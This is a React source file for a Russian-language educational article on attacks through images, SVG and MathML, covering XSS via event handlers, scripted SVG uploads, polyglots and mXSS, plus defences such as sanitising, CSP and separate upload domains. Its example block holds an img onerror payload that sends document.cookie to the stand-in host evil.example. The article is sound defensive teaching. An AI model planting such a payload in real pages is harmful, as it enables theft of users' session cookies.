import CodeBlock from "@/components/CodeBlock";
import Subsection, { Text } from "@/components/Subsection";
import { readAbout } from "@/content/readAbout";
import type { ArticleData } from "@/content/types";

function Body() {
  return (
    <>
      <Subsection>
        <Text>
          <strong>Обработчики событий в атрибутах:</strong> если можно вставить тег или добавить
          атрибуты, достаточно <strong>onerror</strong>, <strong>onload</strong> и подобных. Адрес
          картинки с <strong>javascript:</strong> в старых случаях.
        </Text>
        <Text>
          <strong>Загруженные пользователем файлы:</strong> <strong>SVG содержит скрипты</strong>{" "}
          (элемент script, обработчики), поэтому открытый напрямую как документ, он выполнит код на
          вашем домене (XSS). Файлы с неверным типом и <strong>полиглоты</strong> (картинка,
          являющаяся ещё и скриптом). Также <strong>утечки данных</strong>: адреса без HTTPS,
          трекинговые пиксели, метаданные EXIF с геолокацией.
        </Text>
        <Text>
          <strong>SVG в img и CSS-фоне</strong> скрипты <strong>не выполняет</strong>, но inline и
          открытый напрямую выполняет. <strong>MathML</strong> и SVG внутри HTML имеют собственные
          правила разбора, на которых строили обходы фильтров (<strong>mXSS</strong>).
        </Text>
        <Text>
          <strong>Защита:</strong> <strong>очищать HTML</strong> библиотекой, разрешать{" "}
          <strong>только нужные теги и атрибуты</strong>, отдавать загрузки{" "}
          <strong>с отдельного домена</strong> и с правильным <strong>Content-Type</strong>,{" "}
          <strong>CSP</strong>, проверять и пересохранять изображения, убирать метаданные.
        </Text>
      </Subsection>
      <Subsection title="Примеры:">
        <CodeBlock lang="html">{`<!-- атрибут-обработчик -->
<img src="x" onerror="fetch('https://evil.example/?c=' + document.cookie)">

<!-- SVG со скриптом -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>`}</CodeBlock>
      </Subsection>
    </>
  );
}

export const securityImageSvgAttacks: ArticleData = {
  id: "image-svg-attacks",
  title: "Атаки через изображения, SVG и MathML",
  links: [
    readAbout(
      "безопасность SVG",
      "https://developer.mozilla.org/en-US/docs/Web/SVG/Guides/SVG_as_an_image",
    ),
    readAbout(
      "защита от XSS",
      "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
    ),
  ],
  Body,
};
